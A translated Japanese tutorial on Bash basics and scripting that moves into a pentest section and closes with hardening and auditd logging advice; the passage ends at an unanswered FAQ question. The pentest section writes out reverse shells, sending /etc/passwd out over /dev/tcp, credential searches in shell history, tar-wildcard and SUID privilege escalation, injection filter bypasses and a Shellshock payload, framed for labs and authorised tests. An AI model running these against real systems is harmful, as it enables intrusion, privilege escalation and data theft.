---
title: Bashとは？基本コマンド・if・for・配列をペンテストまで
description: Bashとは何か、基本コマンド、if・for・配列を使ったスクリプトの書き方を例で解説。Windowsでの導入、リバースシェル、権限昇格につながる設定ミスも紹介します。
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash
keyword: bash
ai_label: translated
---
**Bashは、Linuxで最も広く使われているシェルです。ターミナルに入力されたコマンドを読み取って実行するプログラムです。** ここでは基本コマンドから始めて、実際に使えるスクリプトを書くところまで進みます。その後、攻撃側の視点からリバースシェル、権限昇格につながるスクリプトの不備、検証環境でのフィルタ回避を確認します。最後に、それらの穴を塞ぐ方法を説明します。

## Bashとは：意味と役割

Bashは、コマンドを読み取り、実行して結果を表示するプログラムです。正式名称は **Bourne-Again Shell** です。この種のプログラムは **シェル** と呼ばれ、Bashは Linux で最も使われているシェルです。Ubuntu、Debian、[Kali Linux](/ja/articles/kali-linux/) などでは、ほぼ標準で入っています。

Bashは言語としても使えます。手で入力するコマンドをテキストファイルに書き、条件分岐や繰り返しを加えれば、まとめて実行できます。このファイルが **Bashスクリプト** です。

### ターミナル、シェル、Bashの違い

この三つは別のものですが、同時に開くため混同されがちです。

![コマンドを書いてから、それを実行するシステムまで](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O+OCv+ODvOODn+ODiuODqyB8IOOCs+ODnuODs+ODieOCkuabuOOBjeOAgee1kOaenOOCkuiqreOCgOeUu+mdoiZxdW90OywgJnF1b3Q7QmFzaCB8IOOCt+OCp+ODq++8muOCs+ODnuODs+ODieOCkueQhuino+OBl+OBpuWun+ihjOOBmeOCiyZxdW90OywgJnF1b3Q7TGludXggfCDjg5fjg63jgrDjg6njg6DjgpLlrp/ooYzjgZnjgovjgrfjgrnjg4bjg6AmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzc3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4xLiDjgr/jg7zjg5/jg4rjg6s8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI4OCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+44Kz44Oe44Oz44OJ44KS5pu444GN44CB57WQ5p6c44KS6Kqt44KA55S76Z2iPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDciIHgyPSIyODAiIHkyPSIxNDUiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI0IiB5PSIxNDciIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4yLiBCYXNoPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMjExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj7jgrfjgqfjg6vvvJrjgrPjg57jg7Pjg4njgpLnkIbop6PjgZfjgablrp/ooYzjgZnjgos8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjIzMCIgeDI9IjI4MCIgeTI9IjI2OCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI3MCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMDgiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPjMuIExpbnV4PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMzM0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj7jg5fjg63jgrDjg6njg6DjgpLlrp/ooYzjgZnjgovjgrfjgrnjg4bjg6A8L3RleHQ+Cjwvc3ZnPgo=)

ターミナルは画面、シェルはコマンドを受け取る側、Bashはシェルの一つです。今使っているシェルを確認するには、次のコマンドを実行します。

```bash
# ユーザーに割り当てられたシェル
echo $SHELL

# Bashのバージョン
bash --version
```

### Bash、sh、Zshの違い

| シェル | 主な入手先 | 使いどころ |
| --- | --- | --- |
| Bash | ほとんどのLinuxディストリビューション | スクリプトの標準的な選択肢 |
| sh | どこにでもある。Ubuntuでは `dash` へのリンク | 最小限のスクリプトや小さなシステム |
| Zsh | macOSやKali Linux | 手で使うのに便利で、補完候補が多い |

実際に作業を止めてしまうのは、Bashと`sh`の違いです。配列、二重角括弧`[[ ]]`、`/dev/tcp`を使った接続は、`dash`には存在しません。ガイドからコピーしたコマンドが理由なく失敗するなら、たいていそれは`sh`で読まれています。`bash` を実行してから、もう一度試してください。

Oh My Bash と Oh My Zsh は別のシェルではありません。今使っているシェルに追加する、テーマやショートカットの集まりです。

### Git Bashと Windows での Bash

Windows では二つの方法があり、用途が異なります。

- **Git Bash** は Git for Windows に含まれます。エミュレーションで、Git と基本的なコマンドが使えますが、作業環境は Windows のままです。リポジトリ操作や小さなスクリプトに向いています。
- **WSL** は Windows の中で本物の Linux を動かします。最初から Ubuntu が入ります。Bashを学ぶことやセキュリティツールを使うには、こちらが適しています。

WSL を入れるには、PowerShell を管理者として開き、次のコマンドを実行して再起動します。

```powershell
wsl --install
```

### Git Bashのダウンロードとインストール

Git for Windows を `gitforwindows.org` からダウンロードするか、PowerShell から入れます。

```powershell
winget install --id Git.Git -e --source winget
```

その後、スタートメニューから **Git Bash** を開くか、フォルダーを右クリックして開きます。最初に戸惑うのは二点です。ドライブの表記が違うため、`C:\Users` は `/c/Users` と書きます。貼り付けは Ctrl+V ではなく Shift+Ins を使います。

```bash
cd /c/Users
ls -la
git --version
```

Windowsの検証環境でこのインストールを探すと、Git Bash には `bash`、`ssh`、`curl` が一緒に入っていることに気づきます。いずれも企業がすでに承認している本物のプログラムです。

## 最初に覚えたいBashコマンド

以下のコマンドで、システム内を移動し、ファイルを読み、必要なものを探せます。

| コマンド | 役割 |
| --- | --- |
| `pwd` | 今いるフォルダーを表示 |
| `ls -la` | ファイルを一覧表示（隠しファイルと権限も含む） |
| `cd /etc` | フォルダーに移動 |
| `cat file.txt` | ファイルの内容を表示 |
| `cp`、`mv`、`rm` | コピー、移動、削除 |
| `grep testo file.txt` | ファイル内のテキストを検索 |
| `chmod +x script.sh` | ファイルを実行可能にする |
| `man bash` | Bashのマニュアルを開く |

`rm` にはごみ箱がありません。削除したものは元に戻せません。よく使うコマンドの一覧はLinuxでよく使われる100のコマンドにまとめてあります。

### パイプとリダイレクト：コマンドをつなぐ

**パイプ**（`|`）は、あるコマンドの結果を次のコマンドに渡します。**リダイレクト**（`>`）は結果をファイルに書き出します。入出力のチャンネルには番号があります。0は入力、1は通常の出力、2はエラーです。

```bash
# bashを含む行だけ
cat /etc/passwd | grep bash

# 結果を保存（ファイルを上書き）
ls > list.txt

# 末尾に追加（削除はしない）
ls >> list.txt

# 結果とエラーを同じファイルに
ls /etc /missing > all.txt 2>&1

# エラーを捨てる
find / -name "*.conf" 2>/dev/null
```

コマンドを連結するには、`&&` は前のコマンドが成功した場合のみ次を実行し、`||` は失敗した場合のみ実行し、`;` はどちらの場合も実行します。

## Bashスクリプティング：最初のスクリプトを書く

ファイル `hello.sh` を作り、次の内容を書きます。

```bash
#!/bin/bash
# 指定した人に挨拶する
name="$1"
echo "Hello $name"
```

1行目は **shebang** と呼ばれ、ファイルをどのプログラムで読むかを指定します。`/bin/bash` はBashのパスです。`#` で始まる行はコメントです。`$1` は、スクリプト名の後に最初に書く引数です。実行権限を付けて実行します。

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

`./` が必要なのは、Bashがプログラムを探すのは変数 `PATH` に並んだフォルダーだけで、今いるフォルダーは普通そこに含まれないためです。

### 変数、引用符、入力

変数は等号の前後にスペースを入れずに作り、ドル記号を付けて読みます。引用符の種類で挙動が変わります。

```bash
name="Hackita"

# 表示：Hello Hackita
echo "Hello $name"

# 表示：Hello $name
echo 'Hello $name'

# コマンドの結果を変数に入れる
today=$(date +%F)

# スクリプトを使う人に値を尋ねる
read -rp "Address: " ip
```

常に `"$name"` を使う癖をつけてください。つまり二重引用符です。引用符がないと、スペースを含む名前が二つに分かれてしまいます。検証では `ls` を `report finale.txt` に対して実行したところ、二つの別々のファイルを探し、どちらも見つかりませんでした。後で見るように、同じミスが攻撃者に扉を開くこともあります。

#### 特殊変数：$$、$?、$@

Bashはいくつかの変数を自動で設定します。スクリプトを `./script.sh uno due` として実行した場合は次のとおりです。

| 変数 | 中身 |
| --- | --- |
| `$$` | 現在のシェル処理のPID（プロセス番号） |
| `$?` | 直前のコマンドの終了コード。0なら成功 |
| `$0` | スクリプトの名前 |
| `$#` | 渡された値の数。ここでは2 |
| `$@` | 渡された値すべて。必ず二重引用符で囲んで使う |
| `$!` | バックグラウンドで最後に実行したコマンドのPID |

`$$` は、`/tmp/work.$$` のような一時ファイル名でよく見かけます。これは悪い習慣です。番号は推測されやすく、ほかのユーザーが先にそのファイルを用意できてしまいます。そのため `mktemp` を使います。

### 配列（array）

配列は一つの変数の中にあるリストです。番号は0から数えます。

```bash
hosts=(web01 web02 db01)

# 最初の要素：web01
echo "${hosts[0]}"

# 個数：3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### if、elif、else

`[[` の後と `]]` の前には空白が必要です。`if` がうまく動かないときは、まずここを確認します。

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| 条件 | 真になるとき |
| --- | --- |
| `-f` | ファイルが存在し、通常のファイル |
| `-d` | 存在し、フォルダー |
| `-z` | 文字列が空 |
| `==` と `!=` | 文字列が同じ、または異なる |
| `-eq`、`-gt`、`-lt` | 数値が等しい、大きい、小さい |

### for、while、untilのループ

`for` は要素ごとに繰り返し、`while` は条件が真の間繰り返し、`until` は条件が真になるまで繰り返します。

```bash
# 10回繰り返す
for i in {1..10}; do
  echo "$i"
done

# フォルダー内のテキストファイルごと
for f in *.txt; do
  echo "$f"
done

# ファイルを一行ずつ読む
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# ゼロになるまで
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

`for f in $(ls *.txt)` は書かないでください。スペースを含むファイル名が二つに分割されます。`*.txt` だけで正しく動きます。

### 関数

関数は一連のコマンドに名前を付けるものです。関数内では `$1` が最初に渡された値で、`local` は変数をその中だけに閉じ込めます。

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### エラーで止める：set、trap、終了コード

どのコマンドも終了コードという数値を返します。**exit code** と呼ばれ、0は成功、それ以外は問題があったことを示します。`echo $?` で確認できます。Bashは標準ではエラーの後も処理を続けます。スクリプトの先頭に次の行を置くと、より慎重に動きます。

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` は、失敗した最初のコマンドで停止します。ただし `if` の中のコマンドなど例外があります。
- `-u` は、存在しない変数を使ったときに停止します。
- `pipefail` は、パイプの途中のエラーも検出します。これがないと、`false | true` は成功扱いになります。
- `trap ... EXIT` は、結果にかかわらず一時ファイルを削除します。

スクリプトを使う前に、`shellcheck script.sh` で **ShellCheck** に通してください。不足している引用符も見つけてくれます。実行中の各行を表示させたい場合は `bash -x script.sh` を使います。

## ペンテストにおけるBash

攻撃を受けたLinuxサーバーには、ほぼ必ずBashがあります。存在するだけで警告が鳴ることもありません。そのため攻撃者が最初に使うツールの一つです。MITREではこれを手法 T1059.004 として分類しています。以下のコマンドは、ラボ、CTF、書面で許可されたテストのためのものです。

### Bashによるリバースシェル

**リバースシェル**では、侵害された側の機械があなたのマシンに接続します。ファイアウォールは内向きの通信を厳しく見ることが多いため、この方法が成功しやすいです。

![リバースシェル：接続を開くのは被害側です](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDMyMCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDvmlLvmkoPogIUgfCDkvrXlrrPjgZXjgozjgZ/jgrXjg7zjg5Djg7wmcXVvdDssICZxdW90OyEgMiAmZ3Q7IDEgfCDmlLvmkoPogIXjgbjjga7mjqXntprjgpLplovjgY8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwg44Kz44Oe44Oz44OJ44KS6YCB44KL77yI5L6L77yaaWTvvIkmcXVvdDssICZxdW90OzIgJmd0OyAxIHwg57WQ5p6c44KS6L+U44GZJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjMyMCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjMwOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjMwOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjE2MC41MjkiIHk9Ijg5IiB3aWR0aD0iMjM4Ljk0MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4g5pS75pKD6ICF44G444Gu5o6l57aa44KS6ZaL44GPPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIxMzgiIHgyPSIxNTAiIHkyPSIxMzgiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjE0Mi42MTciIHk9IjE2MiIgd2lkdGg9IjI3NC43NjUiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjIuIOOCs+ODnuODs+ODieOCkumAgeOCi++8iOS+i++8mmlk77yJPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyMTEiIHgyPSI0MTAiIHkyPSIyMTEiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwOC42NzkiIHk9IjIzNSIgd2lkdGg9IjE0Mi42NDIiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIyNTciIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjMuIOe1kOaenOOCkui/lOOBmTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjg0IiB4Mj0iMTUwIiB5Mj0iMjg0IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+5pS75pKD6ICFPC90ZXh0PgogIDxyZWN0IHg9IjI4OCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQxNCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+5L615a6z44GV44KM44Gf44K144O844OQ44O8PC90ZXh0Pgo8L3N2Zz4K)

先にリスニング状態にしてから、対象マシンで二行目を実行します。

```bash
# 自分のマシンで
nc -lvnp <PORT>

# 対象マシンで
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` はファイルではありません。Bashがそのパスを見て接続を開くものです。`>&` は結果とエラーをそこへ送り、`0>&1` はそこからコマンドを受け取ります。外側の `bash -c` が必要なのは、コマンドが多くの場合 `sh` によって読まれ、そのときは次のように応答するからです。

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Bashがなくても `nc` があれば、名前付きパイプを使います。

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

何も届かない場合は、443 や 80 のように通常外向きに通過できるポートを試します。

### シェルを安定させる（TTY）

受け取ったばかりのシェルは扱いにくいものです。Ctrl+C で閉じてしまい、`su` が起動を拒否することもあり、矢印キーも効きません。原因は **TTY**、つまり本物のターミナルがないことです。次の手順で与えます。

1. 対象マシンで `python3 -c 'import pty; pty.spawn("/bin/bash")'` を実行します。Pythonがなければ `script /dev/null -qc /bin/bash` を使います。
2. Ctrl+Z を押してシェルを一時停止し、自分のマシンに戻ります。
3. 自分のマシンで `stty raw -echo; fg` を実行し、Enterを押します。
4. 対象マシンで `export TERM=xterm-256color` を実行し、続けて `stty rows <ROWS> columns <COLUMNS>` を入力します。数値は、別のターミナルで `stty size` が表示する値を使います。

### ツールを入れずにポートとファイルを扱う

対象マシンには、[Nmap](/ja/articles/nmap/)が入っていないことが多いです。Bashだけでもポートを試し、ファイルを送ることができます。

```bash
# 内部ネットワークのマシンで開いているポート
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# 自分のマシン側：受信する
nc -lvnp <PORT> > loot.txt

# 対象マシン側：送信する
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

この転送は平文で行われます。実際のテストで顧客のデータをコピーするのは、契約で認められていて、かつ暗号化されている場合だけにしてください。

### 侵入直後に確認すること

重たいツールを動かす前に、次の三つを素早く確認します。

```bash
# コマンドラインに書かれたパスワード
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# 編集できるスクリプト
find / -type f -name "*.sh" -writable 2>/dev/null

# rootとして実行できるもの
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

コマンド履歴が、最短の近道になることがよくあります。今回のラボ例では次のとおりです。

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

パスワードと、試すべきもう一台のサーバーが見つかりました。詳しく調べるには、Linuxの列挙に進むか、LinPEASを使います。

### 誤ったスクリプトからrootへ

rootが `sudo` から、あるいは cronジョブ からスクリプトを実行する場合、そのスクリプトの中のどんなミスも権限昇格の入口になり得ます。次の六つを探してください。すべてBash 5.2で試しました。

| 見つけるもの | 悪用の方法 |
| --- | --- |
| `[[ $SECRET == $input ]]` で引用符がない | パスワードとして `*` と入力すると通ってしまう |
| `eval` に自分の値を渡せる | `; id` を加えると実行される |
| `[[ "$n" -eq 0 ]]` に自分の値を渡せる | `a[$(id >&2)]` で `id` を実行できる |
| 絶対パスではないコマンド | 自分のコマンドを `PATH` の先頭にあるフォルダーに置く |
| 書き込み可能なフォルダーの中の `tar czf backup.tgz *` | オプションとして `tar` が読むファイル名を作る |
| 自分で編集できるスクリプト | 一行加えて待つ |

最初のケースは正しいコードに見えるので注意が必要です。

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

`[[ ]]` の中で、`==` の右側にある引用符のない値はパターンとして扱われ、`*` は「何にでも一致する」という意味です。実際に `*` だけで通過できました。さらに悪いことに、`S*` は通って `A*` は通らないので、一文字ずつ試せばパスワード全体が分かってしまいます。対策は引用符で囲むことです: `"$input"`。

`tar` のワイルドカードを悪用するには、rootがコピーを行うフォルダーで次を実行します。

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

Bashは `*` をファイル名に置き換え、`tar` はそのうちのいくつかをオプションとして解釈します。スクリプトが `./*` を使っていればこの手は効きません。ほかの方法はLinuxでの権限昇格のガイドにまとめてあります。

### SUIDとsudoのBash

**SUID** は、プログラムを所有者の権限で実行させる許可ビットです。`bash` にこの許可が付いていて所有者がrootなら、次の一つで十分です。

```bash
# SUID付きのBash
bash -p

# sudoで許可されたBash
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

重要なのは `euid=0` です。これで root として動作します。`-p` がないと、Bash は自分で権限を落として元のユーザーに戻ります。適切なファイルを見つけたのに動かないと思い込むのは、典型的なミスです。ほかに悪用できるプログラムについては、GTFOBinsを参照してください。

### command injectionのフィルタを回避する

サイトがあなたの入力をシェルに渡しているのに、スペースや特定の単語がブロックされていることがあります。その場合でも、Bashは同じコマンドを多くの書き方で受け付けます。

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` は空白に展開され、引用符とバックスラッシュは実行前に取り除かれます。防御側の教訓は明確です。禁止語のリストでは足りません。ユーザーの入力を直接シェルに渡さないでください。

### 制限付きシェル（rbash）から抜ける

`rbash` は禁止事項が付いたBashです。`cd` を使うこと、コマンド名に `/` を含めること、リダイレクトは禁止されています。`compgen -c` と `echo $PATH` で何が残るかを確認してください。許可されたコマンドの中に別のシェルがあれば、制限はそこで終わります。

```bash
bash

# SSHログイン直後に実行される
ssh user@<IP> -t "bash --noprofile"
```

同じことは、内部でシェルを起動するプログラム、例えば `vim` や `less` にも当てはまります。

### Shellshock（CVE-2014-6271）

Bash 4.3 までは、環境変数の末尾に隠されたコマンドまで実行されていました。CGI（サイトの要求にスクリプトで応答させる古い仕組み）があれば、リクエストを1つ送るだけでサーバーを操作できました。現在でも、更新されていない機器やCTFで見かけます。

```bash
# マシン上の確認：VULNERABLEと表示されれば、脆弱です
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# リモートからの確認
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# コマンドの実行
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

最新版では、最初のコマンドは `test` と表示するだけです。

## 防御：安全なスクリプトと点検

上で見た攻撃のほとんどは、急いで書かれたスクリプトから始まります。rootで動くものは、次を守ってください。

- **すべての変数を引用符で囲む**。`==` の右側も含みます。
- **外部から届く値を `eval` で実行しない**。
- **数値は使う前に検証する**：`case "$n" in ""|*[!0-9]*) exit 1;; esac`
- **コマンドは絶対パスで指定する**。あるいは冒頭で `PATH=/usr/bin:/bin` を設定します。
- **ファイルを渡すときは `*` ではなく `./*` を使う**。
- **権限**：スクリプトとフォルダーの所有者はrootで、編集できるのもrootだけにしてください。
- **パスワードをスクリプトやコマンドラインに書かない**。履歴やプロセス一覧に残ってしまいます。

見覚えのないSUIDファイルも探してください。`bash` のコピーにその許可があれば、開けたままの扉です。次に `~/.bashrc` も確認してください。そこに追加された行は、対話型シェルを開くたびに再実行され、居座るための簡単な方法です。

### ログで確認すべきこと

Bashの履歴は証拠になりません。ユーザー自身が無効化したり消去したりできますし、`HISTCONTROL=ignorespace` ではコマンドの前にスペースを入れるだけで記録されません。ユーザーが制御できないもの、例えば `auditd` を使ってください。次のルールは、Webサーバーのユーザー（DebianとUbuntuでは33）が実行したすべてのプログラムを記録します。

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Webサーバーから起動されたシェル**: `www-data` が `bash` や `sh` を起動していたら、すぐに調べてください。
- **外部への接続を開いたままのBash**: 通常は開きません。リバースシェルの兆候です。
- **`base64 -d` の後に `bash`**: 誰かがコマンドを隠している可能性があります。

サーバーに必要のない外向きの接続も遮断してください。少ない作業で最も多くのリバースシェルを止められる対策です。

## Bashのよくある質問

### Bashはプログラミング言語ですか？

シェルであり、中にスクリプト言語を持っています。変数、条件分岐、ループ、関数があります。他のプログラムを順番に動かすのに向いています。複雑な計算や構造化データを扱うなら、Pythonが適しています。

### シェルとBashの違いは何ですか？

シェルはカテゴリーで、Bashはその一つです。Zsh、Fish、`sh` もシェルです。

### Bashのifで -f は何を意味しますか？

